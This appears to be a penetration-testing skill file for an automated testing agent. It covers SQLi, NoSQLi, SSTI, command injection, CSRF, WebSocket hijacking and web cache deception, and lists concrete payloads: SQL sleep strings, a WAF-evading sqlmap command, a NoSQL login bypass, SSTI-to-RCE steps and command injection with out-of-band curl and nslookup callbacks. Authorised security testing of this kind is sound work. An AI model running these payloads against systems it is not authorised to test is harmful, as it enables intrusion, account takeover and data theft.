---
name: injection-and-client-battery
description: >-
  Full battery for injection-family and client-side classes missing from core P phases: SQLi (error/boolean/time/OOB/second-order), NoSQLi, SSTI, command injection, LDAP/XPath, CSRF, WebSocket (CSWSH + tampering), Web Cache Deception, HTTP smuggling-outside-B06. Includes WAF-safe probe order and blind/OOB confirmation. Every hit uses mandatory label + evidence protocol.
tags:
  - sqli
  - nosqli
  - ssti
  - command-injection
  - csrf
  - websocket
  - cache-deception
  - methodology
---

# 💉 INJECTION & CLIENT BATTERY (SQLi / NoSQLi / SSTI / CMDi / CSRF / WebSocket / Cache-Deception)

**Placement:** run inside P3 for engines, and whenever a Bible (01/03/07/13/15/16/17/20) mentions these classes. Use with `high-value-trap-protocol.md` (400 traps) and `pivot-ladder` (OOB rung 7).

**Order matters (least noisy → most conclusive):** benign probe → differential → time → OOB → exploit. Never start with `' OR 1=1--` on prod.

**Safety:** state-changing tests use `test_dendy_p4_*` markers; time-based ≤ 3s delays; respect `state/safety_limits.md`.

---

## I-1 SQLi — SURGICAL, WAF-AWARE

### Detection (quiet first)
1. **Meta-channel:** send type-mismatched values where ints expected (`id=1e309`, `id=-0`, `id=9999999999999999999`) → watch for driver warnings or changed query plans.
2. **Differential pair:** same param with benign vs quoted/broken input (`'` / `''`) → compare response bytes, timing, error strings. A stable delta = injectable or coerceable.
3. **Context sniffers:** endpoints that sort/limit/search/export are highest yield: `?sort=`, `?order=`, `?filter=`, `?search=`, `?ids[]=`, report generators.

### Confirmation
- **Boolean:** `AND 1=1` vs `AND 1=2` (url-encode; try `'`, `"`, backtick, `)` contexts) → content-length/structure delta.
- **Time:** DB-specific sleep strings: MySQL `SLEEP(3)`, Postgres `pg_sleep(3)`, MSSQL `WAITFOR DELAY`, Oracle `DBMS_LOCK.SLEEP`, SQLite `randomblob` load. Confirm with 2 repeats; natural jitter < 300ms.
- **Error:** only if window allows — cast errors, duplicate-key leaks (`updatexml`), division by zero.

### Extraction choices (data minimization)
1. Prove with **count + one row**: `users` count → `table_name`/`column_name` sample.
2. Prefer UNION only where response size is small and stable.
3. Second-order SQLi: injected via stored profile/address/order note, triggered on admin/export views (chain to B21 stored-XSS contexts).

### Tooling (assistant, not crutch)
- `sqlmap -u <url> --data <body> --level 2 --risk 1 --technique=B,T --tamper=between,space2comment --threads<=4` — always verify its payload manually against `evidence/` capture rules.

---

## I-2 NoSQLi — operator + auth-confusion

- **Probe:** `{"$ne": null}` / `{"$gt": ""}` in JSON creds/search; `user[$ne]=x&pass[$ne]=x` in forms; array smuggling `id[]=...`.
- **Auth bypass:** login `{"email":{"$ne":null},"password":{"$ne":null}}` → if session issued → ATO-adjacent (chain B02).
- **Extraction:** boolean oracle on `$regex` prefix (`^a`, `^b`, …) against a known field (never dump full datasets; prove with 2 chars + count).
- Check REST/filters (`?role[$ne]=user`, `?tenant[$gt]=`) on multi-tenant endpoints (chain B31).

---

## I-3 SSTI — probe → fingerprint → payload

1. **Probe harmless arithmetic:** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`, `{{7*'7'}}` (Jinja vs Twig distinction).
2. **Fingerprint engine** from result (`49` vs `7777777`) and error text (Jinja2/Twig/Freemarker/Velocity/Thymeleaf/Pebble/ERB/Smarty).
3. **Escalate minimally:** read app config or run marker (`{{config}}`, `{{self._TemplateReference__context}}`, Freemarker `Execute` only if sandbox weak). Proof target: RCE marker (`id`) OR sensitive config line — never shell persist on prod.
4. **Blind SSTI:** OOB via `{{ ... ,include("http://OOB/x")}}`-style or timing payloads (engine-specific).
5. Where SSTI lives: email templates, report/PDF generators, CMS widgets, notification names, filename templates (chain upload flows B21).

---

## I-4 Command Injection — quiet marker first

- Glue chars: `; | || && \n $( )` backticks with marker `echo cmdi_$RANDOM` or `printf`.
- **Time:** `;sleep 3`, `$(sleep 3)`, `| ping -c 3 127.0.0.1` (windows variants too).
- **OOB definitive:** `; curl http://<OOB>/x`, `& nslookup <rand>.<OOB>`.
- Contexts: filename params, importers, PDF/image processors, archive extractors, `ping`/`nslookup` utilities, webhook builders.
- If blind and no OOB allowed: output-into-file readback via LFI/download endpoint (B11 chain).

---

## I-5 LDAP / XPath / Expression injections
- LDAP: `*` wildcards, `)(uid=*))` boolean splits on user search, SSO bind endpoints; error differences = oracle.
- XPath: `' or '1'='1` on XML-backed search/auth; count functions for oracle.
- EL/OGNL (Java): `${...}`, `%{...}` probes in params reflected into logs/emails; chain to SSTI if template engine follows.

---

## I-6 CSRF — full battery (not just “is there a token?”)

1. **Inventory:** every state-change endpoint from `map/flow_state_changes.txt` (POST/PUT/DELETE) — that’s your target list.
2. **Token checks:** missing / static / per-session / per-request? entropy? bound to session? verified server-side or just presence-checked?
3. **SameSite/CORS interplay:** `SameSite=None` without `Secure`; `Lax`+GET-based state change; CORS `Access-Control-Allow-Credentials` with reflected origin (then CSRF = one-click XHR).
4. **Content-type confusion:** JSON endpoint accepting `text/plain`/`form` via fetch/no-cors or simple form POST.
5. **Login/Logout CSRF, self-XSS staging**, OAuth `state` missing (forces account-linking CSRF → B02 ATO chains).
6. **Proof:** cross-origin PoC HTML that flips a `test_dendy_p4_*` field on YOUR OWN account, showing victim cookie auto-attached. Label: `[Missing/inadequate CSRF defenses on X] allows [cross-origin site] to [change victim state], resulting in [...]`.

---

## I-7 WebSocket — CSWSH + message abuse

1. **Handshake auth check:** origin not validated → **CSWSH** (cross-site WebSocket hijacking): PoC page connects with victim cookies → same channels as the app.
2. **Message authZ:** subscribe to channels/rooms of other users/tenants (ids from traffic) — WS equivalents of IDOR (B03) and BFLA (B17).
3. **Tampering:** server trusts client fields: `{"room":"admin","asUser":<victim>,"role":"admin"}`; JSON-injection into server-side consumers; unbounded messages → resource abuse (B32 minimal).
4. **Token lifecycle:** query-token reuse after logout; cross-env tokens; per-connection vs per-message auth.
5. Capture full handshake + frames (mitmproxy/burp ws history) into `evidence/` — frames are your RAW proof.

---

## I-8 Web Cache Deception (different beast from B13 poisoning)

1. **Path normalization tricks:** `/account/settings/nonexistent.css`, `/profile;/static/x.js`, `/dashboard%2f.css`, trailing `.css/.js/.png/..%2f`; goal: cache key static-looking while backend returns dynamic HTML.
2. **Rules to test:** delimiter confusion (`;`, `:.`, `%00`), case/encoded path (`/%61ccount`), `..%2f` walk from cached dir into private route.
3. **Victim-impact proof:** load victim-only page URL (crafted) → fetch cached copy unauth after TTL → sensitive HTML present. Use anon fetcher + `Age`/cache-status headers as evidence.
4. Chain: deception → leaked session/PII → B01/B02.

---

## I-9 Deliverables (per battery)
- For each tested parameter/endpoint: one-line result in `state/recon_index.json` or `findings_index.json` on hit (`ptr` to evidence RAW + manifest updated).
- Traps (400/415/417) hit during probes → MPR per `high-value-trap-protocol.md`.
- False trails logged (what was tried, why dead) in `state/critical_thinking_log.md` — negative results are still coverage.

> **Mantra:** Injection is a conversation — ask quietly first, make the server confess, then take exactly what proves the case and no more.
